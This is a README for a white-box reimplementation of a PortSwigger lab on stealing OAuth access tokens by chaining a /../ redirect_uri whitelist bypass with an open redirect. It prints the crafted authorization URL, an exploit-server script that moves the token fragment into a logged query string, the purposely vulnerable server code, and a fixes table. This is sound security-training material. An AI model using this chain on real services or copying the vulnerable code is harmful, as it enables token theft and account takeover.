# Lab: Stealing OAuth access tokens via an open redirect

> **PortSwigger Web Security Academy — PRACTITIONER** · white-box reimplementation (Python/aiohttp + Docker)
>
> **Objective:** chain a flawed `redirect_uri` whitelist (vulnerable to `/../` traversal) with an open redirect on the blog to steal the admin's **access token** (implicit flow), call `/me` with it, and submit the admin's API key.
>
> **Account:** social `wiener:peter`

A white-box recreation: one process plays the **blog** (`blog.lvh.me:4400`), the **social network** (`social.lvh.me:4400`) and the **exploit server** (`exploit.lvh.me:4400`).

---

## 1. TL;DR — run it

```bash
docker compose up --build
```

| Site | URL | Role |
|---|---|---|
| Blog | http://blog.lvh.me:4400 | client app, open redirect at `/post/next?path=` |
| Social network | http://social.lvh.me:4400 | OAuth provider (implicit flow, flawed redirect_uri validation) |
| Exploit server | http://exploit.lvh.me:4400 | token-capturing script + access log |

```bash
python tests/verify_open_redirect.py   # full chain (plain Python, no deps)
```

---

## 2. The challenge

Three flaws chain together:

1. **Flawed whitelist** — the OAuth service validates `redirect_uri` only by prefix (must start with the blog's origin) and never normalizes the path, so `…/oauth-callback/../post?postId=1` passes.
2. **Implicit flow** — `response_type=token` puts the access token in the redirect **fragment** (`#access_token=…`), which servers never see — but browsers preserve across redirects.
3. **Open redirect on the blog** — `/post/next?path=…` redirects to any absolute URL.

Chaining them sends the victim's browser (and its fragment) to the exploit server; a script there converts the fragment into a query string, and the token lands in the access log.

---

## 3. Step-by-step solution (mirrors the official one)

1. Log in via social media and note the token arrives at `/oauth-callback#access_token=…`.
2. In `/auth`, an external `redirect_uri` is **blocked** — but appending `/../post?postId=1` to the whitelisted value is **accepted** (no normalization). Forward it and you land on a blog post with the token still in the fragment.
3. Audit the blog: "Next post" works via `/post/next?path=…` — an open redirect that accepts absolute URLs.
4. Craft the chain URL:

```
/auth?client_id=…&redirect_uri=http://blog…/oauth-callback/../post/next?path=http://exploit…/exploit&response_type=token&scope=openid%20profile%20email&nonce=399721827
```

5. On the exploit server host the script `window.location = '/?'+document.location.hash.substr(1)` — it rewrites the fragment into a query string so the token hits the access log.
6. Deliver the exploit; the victim's token appears in the log as `GET /?access_token=…`.
7. `GET /me` with `Authorization: Bearer STOLEN` → the admin's `apikey`. Submit it.

Raw transcript ([evidence/raw-open-redirect-transcript.txt](evidence/raw-open-redirect-transcript.txt)).

---

## 4. White-box: the vulnerable code

**The prefix-only, non-normalizing whitelist** (`server.py` → `social_auth`):

```python
if not redirect_uri.startswith(BLOG_ORIGIN + "/"):
    return web.Response(status=400, text="redirect_uri not allowed")
# … "/oauth-callback/../post/next?path=…" PASSES: no path normalization
```

**The implicit flow fragment** (same handler): `return web.HTTPFound(f"{redirect_uri}#access_token={token}…")`.

**The open redirect** (`server.py` → `post_next`): `return web.HTTPFound(request.query.get("path", "/"))` — any value, including absolute URLs.

Data flow:

```
victim → GET /auth?redirect_uri=…/oauth-callback/../post/next?path=EXPLOIT/exploit&response_type=token
   → 302 blog /post/next?path=EXPLOIT/exploit#access_token=VICTIM-TOKEN
   → 302 EXPLOIT/exploit#access_token=VICTIM-TOKEN      (fragment preserved!)
   → script: window.location='/?'+hash → GET /?access_token=VICTIM-TOKEN (logged)
attacker → GET /me (Bearer VICTIM-TOKEN) → admin's apikey → submit → solved
```

---

## 5. The fixes

| Layer | Flaw | Fix |
|---|---|---|
| redirect_uri validation | prefix check only, no normalization | exact string match after RFC 3986 normalization; reject `/../` |
| Open redirect | `/post/next?path=` accepts absolute URLs | allowlist relative paths only |
| Flow | implicit flow leaks tokens to the client | prefer authorization-code + PKCE |
| Fragment handling | client scripts can exfiltrate fragments | CSP, careful redirect targets, no tokens in URLs |

---

## 6. Learning checklist

- [ ] Explain why fragments survive redirects but never reach servers directly.
- [ ] Bypass the redirect_uri whitelist with `/../`.
- [ ] Identify the open redirect and chain it with the traversal bypass.
- [ ] Capture the admin's token via the fragment-to-query script and read their API key from `/me`.

---

*White-box reimplementation for the [PortSwigger Labs write-ups collection](../../../README.md). Source: PortSwigger Web Security Academy — [Stealing OAuth access tokens via an open redirect](https://portswigger.net/web-security/oauth/lab-oauth-stealing-oauth-access-tokens-via-an-open-redirect).*